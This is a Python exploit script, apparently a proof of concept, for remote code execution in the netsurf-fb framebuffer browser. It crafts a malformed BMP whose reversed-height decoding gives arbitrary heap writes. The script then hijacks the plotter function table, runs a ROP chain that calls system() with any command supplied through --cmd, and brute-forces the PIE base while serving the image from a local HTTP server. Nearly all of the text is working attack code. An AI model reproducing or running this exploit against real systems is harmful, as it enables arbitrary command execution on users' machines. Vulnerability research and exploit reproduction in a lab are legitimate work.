#!/usr/bin/env python3
# Run inside the container: python3 /opt/poc/exp/exp.py [--cmd 'CMD']
#
# The exploit sweeps a sparse write upward from the decoded pixel buffer into the
# graphics surfaces allocated after it. One attempt generates a payload for one
# PIE base candidate and loads it in a fresh netsurf-fb process. The libc
# system - fopen delta is resolved from the target libc at startup.

import ctypes
import http.server
import os
import socketserver
import struct
import subprocess
import sys
import threading

SITE = "/tmp/site"
IMAGE = "p.bmp"
MARK = "/tmp/win.txt"
PORT = 8080
ATTEMPTS = 1024
PIE_BASE = 0x56555000
PAGE_STEP = 0x1000

# Layout measured on netsurf-fb 3.11-2 (Debian 13 trixie); cell offsets are
# relative to BUF, the decoded pixel buffer.
ROWS = 130000
GADGETS = {"pop_eax": 0xa2300, "pop_ecx": 0x7c263, "pop_ebp": 0x15849,
           "mov_ecx_eax": 0x1a8881, "mov_eax_eax": 0xc60b8,
           "add_eax_ebp": 0xaa457, "call_eax": 0x14019,
           "lea_ecx": 0x1a95e, "hop": 0xc7e77}
GOT = 0x46bdb8
BSS = 0x4a0000
PLOTTERS = [0x264f80, 0x2654e0, 0x268560, 0x264fa0, 0x268870, 0x264f50,
            0x265d50, 0x2665b0, 0x265a70, 0x265b50, 0x268ff0, 0x269380,
            0x2689b0, 0x265b60, 0x268a70, 0x268440, 0x2687b0, 0x266060,
            0x266520, 0x2662c0, 0x265e90]

# libc symbol offsets change across point releases, so read the delta from the
# libc the browser loads instead of pinning it.
_LIBC = ctypes.CDLL("/lib/i386-linux-gnu/libc.so.6")
SYSTEM_FOPEN_DELTA = (ctypes.cast(_LIBC.system, ctypes.c_void_p).value -
                      ctypes.cast(_LIBC.fopen, ctypes.c_void_p).value) & 0xffffffff


def build_cells(base, cmd):
    g = {name: base + off for name, off in GADGETS.items()}

    # Command bytes are staged in .bss with a pop/write gadget pair; the chain
    # then derives system() from the resolved fopen() GOT entry.
    raw = cmd.encode() + b"\x00"
    raw += b"\x00" * ((4 - len(raw) % 4) % 4)
    chain = []
    for i in range(0, len(raw), 4):
        chain += [g["pop_ecx"], base + BSS + i, g["pop_eax"],
                  struct.unpack("<I", raw[i:i + 4])[0], g["mov_ecx_eax"]]
    chain += [g["pop_eax"], base + GOT, g["mov_eax_eax"], g["pop_ebp"],
              SYSTEM_FOPEN_DELTA, g["add_eax_ebp"],
              g["call_eax"], base + BSS, 0xdeadbeef]

    cells = {}
    # The plotter_fns pointer has bits 7 and 8 clear, so OR-ing 0x180 moves it
    # to a zeroed heap area holding the replacement table.
    cells[0x6914c] = 0x180
    # Fake table: every slot keeps its real entry, bitmap drawing (slot 10)
    # becomes a pivot into the chain below.
    for i, off in enumerate(PLOTTERS):
        cells[0x68630 + 4 * i] = base + (GADGETS["lea_ecx"] if i == 10 else off)
    # ret pops the chunk size at surface-4 (0x50); the hop gadget must keep it.
    hop = base + GADGETS["hop"]
    assert hop & 0x50 == 0x50, hex(hop)
    cells[0x6910c] = hop & ~0x50 & 0xffffffff
    for j, value in enumerate(chain):
        cells[0x6954c + 4 * j] = value
    return cells


def write_image(base, cmd, path):
    cells = build_cells(base, cmd)
    pix = ROWS * 4
    size = 14 + 56 + 16 + pix
    d = bytearray(size)
    d[0:2] = b"BM"
    struct.pack_into("<IHHI", d, 2, size, 0, 0, 70)
    # width 1, height -0x40000001: negative height sets reversed and clamps to
    # INT32_MAX, so the sweep walks upward from the pixel buffer.
    struct.pack_into("<IiiHHIIiiII", d, 14, 56, 1, -0x40000001, 1, 32, 3, pix, 0, 0, 0, 0)
    # Identity BITFIELDS masks: each pixel dword is OR-ed into the destination,
    # which on zeroed heap memory is an arbitrary 32-bit write.
    struct.pack_into("<IIII", d, 54, 0xFF, 0xFF00, 0xFF0000, 0xFF000000)
    for off, value in cells.items():
        assert off % 4 == 0 and off + 4 <= pix, hex(off)
        struct.pack_into("<I", d, 70 + off, value & 0xFFFFFFFF)
    with open(path, "wb") as f:
        f.write(d)


class Handler(http.server.SimpleHTTPRequestHandler):
    def __init__(self, *args, **kwargs):
        super().__init__(*args, directory=SITE, **kwargs)

    def do_GET(self):
        # The browser is pointed at /go and follows the redirect to the image.
        if self.path.startswith("/go"):
            self.send_response(302)
            self.send_header("Location", "http://127.0.0.1:%d/%s" % (PORT, IMAGE))
            self.send_header("Content-Length", "0")
            self.end_headers()
            return
        super().do_GET()

    def log_message(self, *args):
        pass


def serve():
    socketserver.TCPServer.allow_reuse_address = True
    server = http.server.ThreadingHTTPServer(("127.0.0.1", PORT), Handler)
    threading.Thread(target=server.serve_forever, daemon=True).start()


def main():
    cmd = "id > " + MARK
    if "--cmd" in sys.argv:
        cmd = sys.argv[sys.argv.index("--cmd") + 1]

    os.makedirs(SITE, exist_ok=True)
    if os.path.exists(MARK):
        os.remove(MARK)
    serve()

    url = "http://127.0.0.1:%d/go" % PORT
    for attempt in range(ATTEMPTS):
        base = PIE_BASE + (attempt % 256) * PAGE_STEP
        write_image(base, cmd, os.path.join(SITE, IMAGE))
        try:
            subprocess.run(["netsurf-fb", "-f", "ram", url], stdout=subprocess.DEVNULL,
                           stderr=subprocess.DEVNULL, timeout=8)
        except subprocess.TimeoutExpired:
            pass
        if os.path.exists(MARK):
            print("SUCCESS attempt=%d base=0x%x" % (attempt, base))
            with open(MARK) as f:
                print(f.read(), end="")
            return 0
        if attempt % 256 == 255:
            print("attempt %d" % (attempt + 1), flush=True)
    print("NO SUCCESS in %d attempts" % ATTEMPTS)
    return 1


if __name__ == "__main__":
    sys.exit(main())
